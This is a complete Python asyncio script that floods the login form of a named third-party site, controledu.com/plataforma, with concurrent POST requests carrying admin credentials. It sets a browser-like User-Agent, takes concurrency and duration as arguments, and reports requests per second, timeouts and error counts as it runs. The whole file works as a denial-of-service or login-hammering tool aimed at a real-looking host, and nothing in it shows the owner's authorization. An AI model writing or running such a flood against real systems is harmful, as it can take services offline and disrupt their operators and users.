#!/usr/bin/env python3
import asyncio, time, sys, collections
import aiohttp

URL   = "https://controledu.com/plataforma/"
DATA  = {"usuario": "admin", "password": "x"}
HDRS  = {"Content-Type": "application/x-www-form-urlencoded",
         "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"}
stats = collections.Counter()

async def worker(session, sem, deadline):
    while time.time() < deadline:
        async with sem:
            try:
                async with session.post(URL, data=DATA, headers=HDRS,
                                        allow_redirects=False,
                                        timeout=aiohttp.ClientTimeout(total=15)) as r:
                    await r.read()
                    stats[r.status] += 1
            except asyncio.TimeoutError:
                stats["timeout"] += 1
            except Exception as e:
                stats[type(e).__name__] += 1

async def report(deadline, t0):
    while time.time() < deadline:
        await asyncio.sleep(5)
        el = time.time() - t0
        total = sum(stats.values())
        print(f"[{el:6.1f}s] {total/el:7.1f} req/s  " +
              " ".join(f"{k}={v}" for k, v in sorted(stats.items(), key=str)))

async def main():
    conc, dur = int(sys.argv[1]), int(sys.argv[2])
    t0, deadline = time.time(), time.time() + dur
    sem = asyncio.Semaphore(conc)
    conn = aiohttp.TCPConnector(limit=conc, limit_per_host=conc, ttl_dns_cache=300)
    async with aiohttp.ClientSession(connector=conn) as s:
        await asyncio.gather(
            *[asyncio.create_task(worker(s, sem, deadline)) for _ in range(conc)],
            asyncio.create_task(report(deadline, t0)))

asyncio.run(main())